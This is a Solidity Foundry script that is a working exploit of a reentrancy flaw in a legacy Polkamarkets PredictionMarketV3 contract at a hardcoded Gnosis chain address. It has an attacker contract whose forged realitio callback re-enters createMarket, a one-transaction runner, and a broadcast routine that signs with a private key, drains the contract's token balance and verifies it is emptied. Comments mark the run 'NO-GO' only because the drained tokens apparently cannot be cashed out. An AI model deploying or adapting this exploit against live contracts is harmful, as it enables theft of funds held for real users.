// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IPredictionMarketV3E72 {
    struct CreateMarketDescription {
        uint256 value;
        uint256 closesAt;
        uint256 outcomes;
        address token;
        uint256[] distribution;
        string question;
        string image;
        address arbitrator;
        uint256 fee;
        uint256 treasuryFee;
        address treasury;
        address realitio;
        uint256 realitioTimeout;
        address manager;
    }

    function createMarket(CreateMarketDescription calldata desc) external returns (uint256);
    function adminResolveMarketOutcome(uint256 marketId, uint256 outcomeId) external returns (uint256);
    function claimLiquidity(uint256 marketId) external;
    function marketIndex() external view returns (uint256);
}

interface IERC20E72 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IFantasyE72 {
    function claimTokens() external;
}

/// @dev Cheap outer createMarket.token whose safeTransferFrom is a no-op.
contract MockCheapTokenE72 {
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
}

/// @notice Classic legacy PredictionMarketV3.createMarket reentrancy (no nonReentrant, unrestricted
/// realitio/manager). The outer createMarket re-enters with the same marketIndex through an
/// attacker-controlled realitio.askQuestionERC20; inner market receives 1 wei target token; outer
/// _addLiquidity credits the market with the PM contract's full balance; adminResolveMarketOutcome
/// + claimLiquidity sends the entire target-token balance to this contract.
contract PolkaV3AttackerE72 {
    IPredictionMarketV3E72 public constant PM =
        IPredictionMarketV3E72(0x503c9f98398dc3433ABa819BF3eC0b97e02B8D04);

    address public immutable cheapToken;
    address public immutable targetToken;
    bool public insideRealitio;

    constructor(address _cheapToken, address _targetToken) {
        cheapToken = _cheapToken;
        targetToken = _targetToken;
    }

    function isAllowedToCreateMarket(address, address) external pure returns (bool) { return true; }
    function isAllowedToResolveMarket(address, address) external pure returns (bool) { return true; }

    function askQuestionERC20(
        uint256 template_id,
        string calldata question,
        address arbitrator,
        uint32 timeout,
        uint32 opening_ts,
        uint256 nonce,
        uint256 tokens
    ) external returns (bytes32) {
        template_id; question; arbitrator; timeout; opening_ts; nonce; tokens;
        if (!insideRealitio) {
            insideRealitio = true;
            uint256[] memory empty;
            IPredictionMarketV3E72.CreateMarketDescription memory inner =
                IPredictionMarketV3E72.CreateMarketDescription({
                    value: 1,
                    closesAt: block.timestamp + 365 days,
                    outcomes: 2,
                    token: targetToken,
                    distribution: empty,
                    question: "inner",
                    image: "",
                    arbitrator: address(this),
                    fee: 0,
                    treasuryFee: 0,
                    treasury: address(this),
                    realitio: address(this),
                    realitioTimeout: 3600,
                    manager: address(this)
                });
            PM.createMarket(inner);
            return bytes32(uint256(1));
        }
        return bytes32(uint256(2));
    }

    function attack() external returns (uint256 marketId, uint256 drained, uint256 balanceBefore) {
        balanceBefore = IERC20E72(targetToken).balanceOf(address(PM));
        require(balanceBefore > 0, "EX72: no target balance in PM");

        if (IERC20E72(targetToken).balanceOf(address(this)) == 0) {
            IFantasyE72(targetToken).claimTokens();
        }
        require(IERC20E72(targetToken).balanceOf(address(this)) >= 1, "EX72: no seed");
        require(IERC20E72(targetToken).approve(address(PM), type(uint256).max), "EX72: approve");

        insideRealitio = false;
        uint256[] memory empty;
        IPredictionMarketV3E72.CreateMarketDescription memory outer =
            IPredictionMarketV3E72.CreateMarketDescription({
                value: balanceBefore,
                closesAt: block.timestamp + 365 days,
                outcomes: 2,
                token: cheapToken,
                distribution: empty,
                question: "outer",
                image: "",
                arbitrator: address(this),
                fee: 0,
                treasuryFee: 0,
                treasury: address(this),
                realitio: address(this),
                realitioTimeout: 3600,
                manager: address(this)
            });

        marketId = PM.createMarket(outer);
        PM.adminResolveMarketOutcome(marketId, 0);
        PM.claimLiquidity(marketId);

        drained = IERC20E72(targetToken).balanceOf(address(this));
        require(IERC20E72(targetToken).balanceOf(address(PM)) == 0, "EX72: PM not drained");
    }
}

/// @notice One-transaction runner: deploys cheap token + attacker, executes reentrancy drain of
/// the target token balance held by legacy PredictionMarketV3. Note drained FantasyERC20 land
/// tokens are non-transferable to any address except the tokenManager (the PM itself), so the
/// runner holds them with zero DEX/cash exit.
contract PolkaAttackRunnerE72 {
    address public constant PM = 0x503c9f98398dc3433ABa819BF3eC0b97e02B8D04;
    address public immutable owner;
    address public immutable targetToken;
    MockCheapTokenE72 public immutable cheapToken;
    PolkaV3AttackerE72 public immutable attacker;
    uint256 public immutable marketId;
    uint256 public immutable pmBalanceBefore;
    uint256 public immutable drained;

    constructor(address _owner, address _targetToken) {
        owner = _owner;
        targetToken = _targetToken;
        cheapToken = new MockCheapTokenE72();
        attacker = new PolkaV3AttackerE72(address(cheapToken), _targetToken);
        (marketId, drained, pmBalanceBefore) = attacker.attack();
        require(marketId > 0 && drained >= pmBalanceBefore, "EX72: drain failed");
    }
}

/// @notice Guarded reference execution for EX-72 (Polkamarkets legacy PredictionMarketV3
/// createMarket reentrancy). VERDICT NO-GO at Gnosis pin 49912061: drained FantasyERC20 land
/// tokens are non-transferable and have no DEX/cash exit; current expected USD = $0.
/// Reads PRIVATE_KEY / RPC_URL from env only; no key is stored in any file.
contract Ex72Polka is Script {
    address constant PM_MAIN = 0x503c9f98398dc3433ABa819BF3eC0b97e02B8D04;
    address constant PM2 = 0xDcBe79f74c98368141798eA0b7b979B9bA54b026;
    address constant VOZ = 0x8469e67116BAE54B40ce128B05bb9fF0e536C247;
    address constant PCL = 0x1997C21C3488741A399e0AeC6d856876573C223c;
    bytes32 constant H_PM_MAIN = 0x6c8a2de1ff5d2c84a8d65c4dd913b4866e2c3dea2e8d501d1ac5cadc3338e444;

    function _callOptional(address target, bytes memory data) internal view returns (bool ok, bytes memory ret) {
        (ok, ret) = target.staticcall(data);
    }

    function run() external {
        require(block.chainid == 100, "EX72: chain-id must be 100 (Gnosis)");
        require(keccak256(PM_MAIN.code) == H_PM_MAIN, "EX72: PM codehash changed");
        require(PM2.code.length > 0, "EX72: PM2 missing");

        address token = vm.envOr("EX72_TOKEN", VOZ);
        require(token.code.length > 0, "EX72: token has no code");
        if (token == PCL) revert("EX72: PCL is paused on Gnosis");

        (bool okTm, bytes memory retTm) = _callOptional(token, abi.encodeWithSignature("tokenManager()"));
        if (okTm && retTm.length >= 32) {
            address tm = abi.decode(retTm, (address));
            require(tm == PM_MAIN, "EX72: tokenManager is not PM_MAIN");
        }
        (bool okP, bytes memory retP) = _callOptional(token, abi.encodeWithSignature("paused()"));
        if (okP && retP.length >= 32) {
            require(!abi.decode(retP, (bool)), "EX72: token paused");
        }
        uint256 pmBefore = IERC20E72(token).balanceOf(PM_MAIN);
        require(pmBefore > 0, "EX72: PM target balance is zero");
        uint256 idx = IPredictionMarketV3E72(PM_MAIN).marketIndex();

        console2.log("EX72 chainid", block.chainid);
        console2.log("EX72 block", block.number);
        console2.log("EX72 PM_MAIN", PM_MAIN);
        console2.log("EX72 target token", token);
        console2.log("EX72 PM marketIndex", idx);
        console2.log("EX72 PM target token balance", pmBefore);
        console2.log("EX72 token seed claimTokens amount", IERC20E72(token).balanceOf(address(this)));

        bool preflightOnly = vm.envOr("EX72_PREFLIGHT_ONLY", false);
        if (preflightOnly) {
            console2.log("EX72 preflight-only OK (no transaction signed or sent)");
            return;
        }

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attackerEoa = vm.addr(pk);
        vm.startBroadcast(pk);
        PolkaAttackRunnerE72 runner = new PolkaAttackRunnerE72(attackerEoa, token);
        console2.log("EX72 runner", address(runner));
        console2.log("EX72 attacker contract", address(runner.attacker()));
        console2.log("EX72 drained marketId", runner.marketId());
        console2.log("EX72 drained tokens", runner.drained());
        vm.stopBroadcast();
        require(IERC20E72(token).balanceOf(PM_MAIN) == 0, "EX72: PM not drained");
        require(runner.drained() >= pmBefore, "EX72: drained below prior PM balance");
        console2.log("EX72 PM target balance after", IERC20E72(token).balanceOf(PM_MAIN));
        console2.log("EX72 runner token balance after", IERC20E72(token).balanceOf(address(runner)));
    }
}
